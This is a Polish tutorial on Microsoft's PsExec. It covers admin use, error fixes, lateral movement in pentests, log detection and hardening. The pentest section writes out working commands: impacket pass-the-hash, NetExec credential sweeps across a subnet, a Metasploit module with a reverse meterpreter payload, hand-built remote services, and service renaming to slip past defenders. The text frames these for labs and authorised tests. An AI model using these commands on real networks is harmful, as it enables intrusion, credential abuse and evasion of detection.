---
title: "PsExec: pobieranie, polecenia, błędy i użycie w pentestach"
description: "PsExec krok po kroku: oficjalne pobieranie, polecenia zdalne, PowerShell, SYSTEM i Access denied. Dalej pass the hash z Impacketem, ślady w logach i obrona."
image: /psexec-windows-download-comandi-lateral-movement.webp
draft: false
date: 2027-01-01
categories:
  - windows
subcategories:
  - active-directory
tags:
  - PsExec
  - Sysinternals
  - Windows
  - Active Directory
  - Lateral Movement
slug: psexec
keyword: psexec
ai_label: translated
---
**PsExec to narzędzie Microsoftu, które wykonuje polecenie na innym komputerze z Windowsem przez sieć.** Tutaj znajdziesz oficjalne źródło pobierania, gotowe polecenia i rozwiązania najczęstszych błędów. Dalej strona ofensywna: jak go użyć do ruchu bocznego, także z Kali i samym hashem, jakie ślady zostawia i jak go zatrzymać.

## Czym jest PsExec i do czego służy

PsExec wchodzi w skład **PsTools**, darmowego zestawu narzędzi Sysinternals należącego do Microsoftu. Podajesz nazwę komputera i polecenie, on uruchamia je tam i odsyła wynik. Na zdalnym komputerze nie musisz nic wcześniej instalować.

Administrator używa go, żeby uruchomić sprawdzenie na wielu maszynach albo naprawić zdalny komputer. Atakujący robi to z tego samego powodu: mając ważne hasło, przeskakuje z jednego komputera na kolejny. MITRE katalogizuje go jako S0029 i łączy z grupami takimi jak Volt Typhoon, Turla i Akira.

## Jak pobrać i zainstalować PsExec

PsExec pobierzesz tylko z [oficjalnej strony Microsoftu](https://learn.microsoft.com/en-us/sysinternals/downloads/psexec). Plik `psexec.exe` pobrany skądkolwiek indziej mógł zostać zmodyfikowany. Z poziomu PowerShella:

```powershell
Invoke-WebRequest -Uri "https://download.sysinternals.com/files/PSTools.zip" -OutFile PSTools.zip
Expand-Archive PSTools.zip -DestinationPath C:\Tools\PSTools\

# Sprawdza podpis Microsoftu
Get-AuthenticodeSignature C:\Tools\PSTools\PsExec64.exe | Format-List Status, SignerCertificate
```

Instalatora nie ma: skopiuj program do folderu ze zmiennej `PATH` i uruchom. W archiwum znajdziesz `PsExec.exe` i `PsExec64.exe`, ten drugi dla systemów 64-bitowych. Za pierwszym razem zaakceptuj licencję, bo inaczej skrypt utknie, czekając na okno:

```cmd
copy C:\Tools\PSTools\PsExec.exe C:\Windows\System32\
psexec -accepteula
```

Działa od Windows 8.1 i Windows Server 2012 wzwyż. Jeśli antywirus zgłasza go jako „remote admin”, to nie znaczy, że jest zainfekowany: Microsoft tłumaczy, że narzędzia są czyste, ale były wykorzystywane przez wirusy.

## Jak działa PsExec

PsExec korzysta z elementów, które Windows już ma: udostępniania plików (**SMB**, port 445) i usług, czyli programów działających w tle.

![Co robi PsExec, gdy uruchamiasz polecenie](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDM5MyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtUd8OzaiBQQyB8IEtvbXB1dGVyIHpkYWxueSZxdW90OywgJnF1b3Q7ISAxICZndDsgMiB8IFdjaG9kemkgZG8gdWR6aWHFgnUgYWRtaW5pc3RyYWN5am5lZ28mcXVvdDssICZxdW90OzEgJmd0OyAyIHwgS29waXVqZSBwbGlrIFBTRVhFU1ZDLmV4ZSZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCBUd29yenkgaSB1cnVjaGFtaWEgdXPFgnVnxJkgUFNFWEVTVkMmcXVvdDssICZxdW90OzIgJmd0OyAxIHwgT2RzecWCYSB3eW5payBwb2xlY2VuaWEmcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iMzkzIiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjE0NiIgeTE9Ijc1IiB4Mj0iMTQ2IiB5Mj0iMzgxIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjQxNCIgeTE9Ijc1IiB4Mj0iNDE0IiB5Mj0iMzgxIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPHJlY3QgeD0iNzkuNDQ0NiIgeT0iODkiIHdpZHRoPSI0MDEuMTExIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTExIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj4xLiBXY2hvZHppIGRvIHVkemlhxYJ1IGFkbWluaXN0cmFjeWpuZWdvPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIxMzgiIHgyPSI0MTAiIHkyPSIxMzgiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjEyNS42NjkiIHk9IjE2MiIgd2lkdGg9IjMwOC42NjMiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIxODQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjIuIEtvcGl1amUgcGxpayBQU0VYRVNWQy5leGU8L3RleHQ+CiAgPGxpbmUgeDE9IjE0NiIgeTE9IjIxMSIgeDI9IjQxMCIgeTI9IjIxMSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iNjguODUxNiIgeT0iMjM1IiB3aWR0aD0iNDIyLjI5NyIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjI1NyIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+My4gVHdvcnp5IGkgdXJ1Y2hhbWlhIHVzxYJ1Z8SZIFBTRVhFU1ZDPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIyODQiIHgyPSI0MTAiIHkyPSIyODQiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjE0Ni4yNzciIHk9IjMwOCIgd2lkdGg9IjI2Ny40NDYiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIzMzAiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjQuIE9kc3nFgmEgd3luaWsgcG9sZWNlbmlhPC90ZXh0PgogIDxsaW5lIHgxPSI0MTQiIHkxPSIzNTciIHgyPSIxNTAiIHkyPSIzNTciIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMTQ2IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5Ud8OzaiBQQzwvdGV4dD4KICA8cmVjdCB4PSIyODgiIHk9IjI0IiB3aWR0aD0iMjUyIiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSI0MTQiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPktvbXB1dGVyIHpkYWxueTwvdGV4dD4KPC9zdmc+Cg==)

Wynik wraca przez **named pipe**, kanał z nazwą, przez który dwa programy komunikują się ze sobą. Na końcu usługa jest usuwana. Nie ma żadnego przełącznika do włączenia PsExec: na zdalnym komputerze muszą być spełnione trzy warunki.

- **Otwarty port 445** w stronę zdalnego komputera.
- **Konto administratora** na tym komputerze. Nie musisz należeć do grupy Domain Admins.
- **Dostępny i zapisywalny udział `ADMIN$`**: to folder `C:\Windows` widziany z sieci, który Windows tworzy sam.

Żeby sprawdzić wszystko naraz, spróbuj połączyć się z udziałem. Gwiazdka sprawia, że pojawia się prośba o hasło, więc nie zostaje ono zapisane:

```cmd
net use \\192.168.10.50\ADMIN$ /user:CORP\administrator *
```

Szczegóły protokołu są w przewodniku o SMB i porcie 445.

## Polecenia PsExec: składnia i przykłady

Najpierw komputer, potem opcje, na końcu polecenie do wykonania:

```cmd
psexec \\computer [options] command [arguments]
```

| Opcja | Co robi |
| --- | --- |
| `-u` i `-p` | Użytkownik i hasło. Bez `-p` program pyta o hasło i nie widać go na ekranie |
| `-s` | Uruchamia jako SYSTEM, najpotężniejsze konto na maszynie |
| `-h` | Używa pełnych uprawnień administratora, jeśli konto je ma |
| `-i` | Pokazuje program na pulpicie wskazanej sesji |
| `-c` | Najpierw kopiuje twój program na zdalny komputer |
| `-d` | Nie czeka, aż program się zakończy |
| `-l` | Uruchamia z uprawnieniami użytkownika ograniczonego |
| `-w` | Folder roboczy na zdalnym komputerze |
| `-n` | Sekundy oczekiwania na połączenie |
| `-r` | Zmienia nazwę usługi |
| `-accepteula`, `-nobanner` | Bez okna z licencją, bez nagłówka |

Unikaj `-p`, kiedy możesz. W sieci hasło jest przesyłane zaszyfrowane, ale na twoim komputerze zostaje w linii poleceń, którą dzienniki systemu Windows mogą zapisać.

### Otwieranie zdalnego wiersza poleceń

To najczęstsze zastosowanie: okno `cmd`, które pracuje na drugim komputerze.

```cmd
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd.exe
```

Wpisz `hostname`, żeby mieć pewność, gdzie jesteś, a `exit`, żeby wyjść. Jeśli wystarczy jedno polecenie, wpisz je na końcu:

```cmd
:: Konfiguracja sieci
PsExec.exe \\192.168.10.50 -u CORP\administrator ipconfig /all

:: Kto jest zalogowany
PsExec.exe \\192.168.10.50 -u CORP\administrator query user

:: Z potokiem potrzebne jest cmd /c
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd /c "dir C:\Users | findstr /i admin"
```

Bez `-u` polecenie działa na twoim koncie, ale stamtąd nie dotrze do innych zasobów sieciowych. Jeśli ma czytać udostępniony folder, wskaż użytkownika za pomocą `-u`.

### PsExec jako SYSTEM albo administrator

Z `-s` polecenie działa jako **SYSTEM**. Przydaje się do rzeczy, których nie tknie nawet administrator, na przykład kluczy rejestru SAM i SECURITY. Działa też na twoim komputerze, jeśli nie podasz komputera:

```cmd
:: Wiersz poleceń jako SYSTEM na komputerze zdalnym
PsExec.exe \\192.168.10.50 -u CORP\administrator -s cmd.exe

:: Rejestr systemowy jako SYSTEM na twoim PC
psexec -i -d -s c:\windows\regedit.exe
```

```text
C:\Windows\system32> whoami
nt authority\system
```

Żeby mieć pełne prawa swojego konta bez przechodzenia na SYSTEM, użyj `-h`. Przy drugim przykładzie otwórz wiersz poleceń przez „Uruchom jako administrator”.

### PsExec z PowerShellem

PowerShell to zwykły program jak każdy inny: wstawiasz go na miejsce `cmd.exe`. Przy skrypcie najpierw skopiuj go na zdalny komputer i podaj pełną ścieżkę, bo `-c` kopiuje tylko pliki wykonywalne:

```cmd
:: Pojedyncze polecenie
PsExec.exe \\192.168.10.50 -u CORP\administrator powershell.exe -NoProfile -Command "Get-Process | Select-Object -First 5"

:: Skrypt
copy C:\Tools\inventory.ps1 \\192.168.10.50\C$\Windows\Temp\inventory.ps1
PsExec.exe \\192.168.10.50 -u CORP\administrator powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Windows\Temp\inventory.ps1
```

### Uruchamianie programów, plików wsadowych i MSI

```cmd
:: Kopiuje program z twojego PC i go uruchamia
PsExec.exe \\192.168.10.50 -u CORP\administrator -c C:\Tools\agent.exe

:: Plik wsadowy, który już tam jest
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd /c C:\Scripts\cleanup.bat

:: Pakiet MSI, bez okien i bez restartu
copy C:\Installers\7z2501-x64.msi \\192.168.10.50\C$\Windows\Temp\7z2501-x64.msi
PsExec.exe \\192.168.10.50 -u CORP\administrator msiexec /i C:\Windows\Temp\7z2501-x64.msi /qn /norestart
```

Ścieżki podawane po poleceniu są zawsze ścieżkami zdalnego komputera.

### Kilka komputerów naraz

Wpisz w pliku tekstowym po jednej nazwie w wierszu i przekaż go przez znak @:

```cmd
PsExec.exe @targets.txt -u CORP\administrator hostname
```

Z `\\*` polecenie uruchomi się na wszystkich komputerach domeny. Najpierw sprawdź na jednym: inaczej jeden błąd powtórzy się na wszystkich.

### Włączanie usług i zdalny restart komputera

To zadania, do których administrator najczęściej sięga po PsExec, zwykle gdy inne metody dostępu są jeszcze wyłączone:

```cmd
:: Włącza PowerShell Remoting
PsExec.exe \\192.168.10.50 -u CORP\administrator -s powershell.exe -NoProfile -Command "Enable-PSRemoting -Force"

:: Włącza Pulpit zdalny
PsExec.exe \\192.168.10.50 -u CORP\administrator -s reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f

:: Aktualizuje zasady grupy
PsExec.exe \\192.168.10.50 -u CORP\administrator gpupdate /force

:: Restart za minutę: tutaj PsExec nie jest potrzebny
shutdown /r /m \\192.168.10.50 /t 60
```

Dla Pulpitu zdalnego musi być też włączona jego reguła w zaporze. Atakujący używa tych samych poleceń, żeby otworzyć sobie drugą drogę: jeśli znajdziesz je w logach, zapytaj, kto je uruchomił.

## PsExec: Access is denied i inne błędy

**Access is denied** (odmowa dostępu) ma trzy częste przyczyny:

1. **Konto nie jest administratorem** na tym komputerze. Sprawdzisz to poleceniem `net use`, jak wyżej.
2. **To konto lokalne, a Windows odbiera mu prawa przy połączeniach przez sieć.** To zabezpieczenie UAC: dotyczy kont lokalnych, nie domenowych. Czystym rozwiązaniem jest konto domenowe, które jest administratorem tego PC.
3. **Antywirus blokuje** kopiowanie pliku albo tworzenie usługi. Sprawdź jego komunikaty na zdalnym komputerze.

Żeby sprawdzić, czy zabezpieczenie UAC jest włączone, na zdalnym komputerze:

```cmd
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy
```

Jeśli wartość nie istnieje albo wynosi 0, zabezpieczenie działa. Przy 1 jest wyłączone: w laboratorium to w porządku, w firmie nie, bo ponownie otwiera drogę skradzionym kontom lokalnym.

| Komunikat | Co sprawdzić |
| --- | --- |
| „PsExec” nie jest rozpoznawany jako polecenie | Wiersz poleceń nie znajduje pliku: wejdź do folderu, w którym go wypakowałeś, albo skopiuj go do `C:\Windows\System32` |
| `The network path was not found` | Komputer wyłączony, zła nazwa albo port 445 zamknięty. Spróbuj z adresem IP |
| `Couldn't install PSEXESVC service` | Uprawnienia, antywirus albo wyłączony udział `ADMIN$` |
| `The specified service already exists` | Została stara usługa: usuń ją poleceniem `sc delete PSEXESVC` |
| `The handle is invalid` | Spróbuj z `-h` albo `-i` |

## PsExec w penteście: ruch boczny

Ruch boczny to przejście z przejętego komputera na kolejne. Mając hasło albo hash administratora, PsExec daje shell SYSTEM w kilka sekund. Poniższe polecenia są przeznaczone do laboratoriów, CTF i testów autoryzowanych na piśmie.

Poświadczenia zwykle pochodzą ze zrzutu poświadczeń, z Kerberoastingu albo z hasła użytego ponownie. Zanim uruchomisz PsExec wszędzie, sprawdź w BloodHound, która maszyna przybliży cię do celu: każda próba zostawia ślady.

### impacket-psexec z Kali

Z Linuksa używa się `psexec.py` z Impacketu, który na Kali nazywa się `impacket-psexec`. Robi to samo, ale z inną usługą, a zamiast hasła przyjmuje także hash albo bilet:

```bash
# O hasło zapyta program
impacket-psexec CORP/administrator@192.168.10.50

# Z hashem NT (pass the hash)
impacket-psexec -hashes :<NTHASH> CORP/administrator@192.168.10.50

# Z biletem Kerberos, który już masz
export KRB5CCNAME=administrator.ccache
impacket-psexec -k -no-pass CORP.LOCAL/administrator@fileserver01.corp.local

# Pojedyncze polecenie, bez otwierania shella
impacket-psexec CORP/administrator@192.168.10.50 "ipconfig /all"
```

```text
[*] Requesting shares on 192.168.10.50.....
[*] Found writable share ADMIN$
[*] Uploading file hKpLm9xQ.exe
[*] Opening SVCManager on 192.168.10.50.....
[*] Creating service aBcD on 192.168.10.50.....
[*] Starting service aBcD.....
[!] Press help for extra shell commands

C:\Windows\system32> whoami
nt authority\system
```

Pass the hash działa, bo Windows przy uwierzytelnianiu NTLM używa hasha, a nie hasła. Przy Kerberosie podawaj nazwę komputera, nigdy IP. Z poziomu shella `lget` pobiera plik, a `lput` wysyła go na zdalny komputer. Jeśli znaki wyświetlają się źle, dopisz `-codec ibm850`, a na polskim Windowsie zamiast 850 wpisz 852.

### Sprawdzenie, gdzie działają poświadczenia

NetExec sprawdza jedno konto w całej sieci. Tam, gdzie pojawia się `Pwn3d!`, jesteś administratorem, więc PsExec zadziała:

```bash
nxc smb 192.168.10.0/24 -u administrator -H <NTHASH>

# Uruchamia polecenie
nxc smb 192.168.10.50 -u administrator -H <NTHASH> -x "whoami" --exec-method smbexec
```

Najpierw poznaj regułę blokowania kont. Błędny hash sprawdzany wielokrotnie może zablokować prawdziwego użytkownika.

### PsExec w Metasploicie

Moduł w Metasploicie robi to samo i zostawia sesję Meterpreter. W `SMBPass` możesz podać hasło albo parę hashy:

```text
msf > use exploit/windows/smb/psexec
set RHOSTS 192.168.10.50
set SMBDomain CORP
set SMBUser administrator
set SMBPass <LMHASH>:<NTHASH>
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.10.5
run
```

Moduł wgrywa program na cel, przez co antywirus łatwiej go wykryje i zatrzyma.

### Ten sam efekt bez PsExec

PsExec automatyzuje coś, co Windows potrafi zrobić z `sc.exe`. Jeśli nie możesz wgrywać własnych narzędzi, utwórz usługę sam:

```cmd
:: Tworzy usługę, uruchamia ją i odczytuje wynik
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\Windows\Temp\o.txt" start= demand
sc.exe \\TARGET start HTSvc
type \\TARGET\C$\Windows\Temp\o.txt

:: Czyści
sc.exe \\TARGET delete HTSvc
del \\TARGET\C$\Windows\Temp\o.txt
```

Uruchomienie kończy się błędem przekroczenia limitu czasu, bo `cmd.exe` nie jest prawdziwą usługą. Polecenie jednak już się wykonało. Jeśli natomiast maszyna ma wyjście do internetu, PsExec można uruchomić bez jego pobierania:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

### Zmiana nazwy usługi: co pozostaje widoczne

W uzgodnionym teście możesz sprawdzić, czy obrońcy szukają tylko nazwy `PSEXESVC`:

```cmd
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

```bash
impacket-psexec CORP/administrator@192.168.10.50 -service-name HTSvc -remote-binary-name svcvol.exe
```

Zmienia się nazwa, reszta nie. Windows i tak rejestruje nową usługę. W kodzie Impacketa 0.13.1 nazwy pipe też zostają te same: główna nazywa się `RemCom_communicaton`, z literówką, jakiej nie ma żaden zwykły program.

## Alternatywy dla PsExec

| Narzędzie | Port | Kopiuje plik | Tworzy usługę | Kiedy wybrać |
| --- | --- | --- | --- | --- |
| PsExec | 445 | Tak | Tak | Pracujesz w Windows i potrzebujesz od razu SYSTEM |
| impacket-psexec | 445 | Tak | Tak | Jesteś na Linuksie albo masz tylko hash |
| smbexec | 445 | Nie | Tak, przy każdym poleceniu | Wgrywany program jest blokowany |
| wmiexec | 135 i 445 | Nie | Nie | Chcesz uniknąć usługi |
| dcomexec | 135 i 445 | Nie | Nie | WMI jest zablokowane |
| Evil-WinRM | 5985 | Nie | Nie | WinRM jest aktywny i chcesz PowerShella |

Do codziennego administrowania swoimi komputerami najlepszym wyborem jest PowerShell Remoting: bez kopiowania plików i bez tworzenia usług. PsExec nadal jest wygodny, gdy WinRM jest wyłączony albo potrzebujesz SYSTEM.

## PSEXESVC.exe: rozpoznawanie PsExec w logach

`PSEXESVC.exe` to część PsExec działająca na zdalnym komputerze, w `C:\Windows`. Jeśli ją znajdziesz, a żaden administrator nie używa PsExec, traktuj to jak włamanie, dopóki nie będziesz mieć wyjaśnienia.

| Zdarzenie | Dziennik | Co ci mówi |
| --- | --- | --- |
| 7045 | System | Zainstalowano usługę: nazwa, plik i konto |
| 4697 | Security | To samo, jeśli włączony jest audyt „Security System Extension” |
| 4624 typ 3 | Security | Logowanie przez sieć: kto i skąd |
| 4672 | Security | Logowanie miało uprawnienia administratora |
| 5145 | Security | Plik otwarty albo zapisany w `ADMIN$` |
| Sysmon 11 | Sysmon | Plik utworzony w `C:\Windows` |
| Sysmon 17 i 18 | Sysmon | Pipe utworzony albo użyty |

Zacznij od 7045, który nie wymaga konfiguracji. Szukaj wszystkich nowych usług, nie tylko tych o słynnej nazwie:

```powershell
Get-WinEvent -FilterHashtable @{LogName='System'; Id=7045} |
    Select-Object TimeCreated, Message
```

Potem połącz sygnały: logowanie typu 3, nowy plik w `C:\Windows` i nowa usługa w tej samej minucie to PsExec albo jego odpowiednik, pod dowolną nazwą. Co znaczy typ 3, wyjaśnia przewodnik po typach logowania.

### Ślady, które często umykają

Otworzyliśmy oficjalny program, żeby zobaczyć, co zapisuje, bez jego uruchamiania. Oprócz usługi używa pliku klucza:

- **`PSEXEC-<HOST>-<8 digits>.key`** w `C:\Windows`. Nazwa zawsze ma ten wzorzec, więc to dobra wskazówka, nawet gdy usługa nazywa się inaczej.
- **`\pipe\PSEXESVC`**, pipe PsExec. Dla Impacketa szukaj `RemCom_`.
- **`EulaAccepted`** w rejestrze komputera, z którego wyszedł atak: pokazuje, że ktoś tam użył PsExec.

```powershell
# Na atakowanym komputerze
Get-ChildItem C:\Windows\PSEXEC-*.key

# Na komputerze, z którego wyszedł atak, jako podejrzany użytkownik
reg query HKCU\Software\Sysinternals\PsExec /v EulaAccepted
```

### Usuwanie pozostałej usługi

Jeśli połączenie się zerwie, usługa może zostać. Jeśli podejrzewasz atak, najpierw zabezpiecz pliki i logi, a potem:

```cmd
sc query PSEXESVC
sc stop PSEXESVC
sc delete PSEXESVC
del C:\Windows\PSEXESVC.exe
```

## Jak bronić się przed PsExec

PsExec nie wykorzystuje luki: używa ważnych poświadczeń. Usunięcie programu niewiele daje, liczy się to, żeby skradzione hasła były bezużyteczne. Od najważniejszego:

1. **Różne hasła dla każdego lokalnego administratora**, za pomocą [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview), który zmienia je sam. Wtedy ukradziony hash działa tylko na jednym PC.
2. **Port 445 zamknięty między komputerami użytkowników.** Dwie stacje niemal nigdy nie muszą ze sobą rozmawiać, wystarczy zapora Windows.
3. **`LocalAccountTokenFilterPolicy` ustawione na 0** albo nieobecne, tak jak domyślnie ustawia to Windows.
4. **Reguła Defendera** blokująca procesy tworzone przez PsExec i WMI. Włącz ją najpierw w trybie samego rejestrowania.
5. **Administratorzy domeny tylko na serwerach, które tego wymagają**, nigdy na zwykłych PC.

Regułę Defendera włącza się tak, w PowerShellu uruchomionym jako administrator:

```powershell
# Najpierw tylko rejestrowanie, żeby zobaczyć, co by zablokowało
Add-MpPreference -AttackSurfaceReductionRules_Ids d1e49aac-8f56-4280-b9ba-993a6d77406c -AttackSurfaceReductionRules_Actions AuditMode
```

Gdy w logach nie pojawiają się już uprawnione przypadki użycia, przejdź z `AuditMode` na `Enabled`. Nie używaj jej, jeśli zarządzasz komputerami przez Microsoft Configuration Manager: jego klient zależy od WMI.

## Najczęstsze pytania o PsExec

### Czy PsExec to wirus, czy jest bezpieczny?

Nie, to podpisane przez Microsoft narzędzie, więc jest bezpieczne, jeśli pobierzesz je z oficjalnej strony. Antywirusy je zgłaszają, bo używa go wielu atakujących.

### Jak uruchomić PsExec jako inny użytkownik?

Z `-u DOMAIN\user`. Program zapyta o hasło. Żeby mieć pełne uprawnienia administratora, dodaj `-h`.

### Czy PsExec działa z hashem zamiast hasła?

Nie, wersja Sysinternals nie ma opcji na hash. `impacket-psexec` tak, z `-hashes`.

### Czy PsExec jest w Windows 11?

Nie, trzeba go pobrać osobno. Potem używa się go tak jak w poprzednich wersjach.

### Czy PsExec zostawia ślady?

Tak: co najmniej zdarzenie 7045 i logowanie przez sieć. Zmiana nazwy usługi ich nie usuwa.

## Źródła

- [PsExec - Sysinternals - Microsoft Learn](https://learn.microsoft.com/en-us/sysinternals/downloads/psexec)
- [PsExec, Software S0029 - MITRE ATT&CK](https://attack.mitre.org/software/S0029/)
- [Attack surface reduction rules reference - Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/attack-surface-reduction-rules-reference)
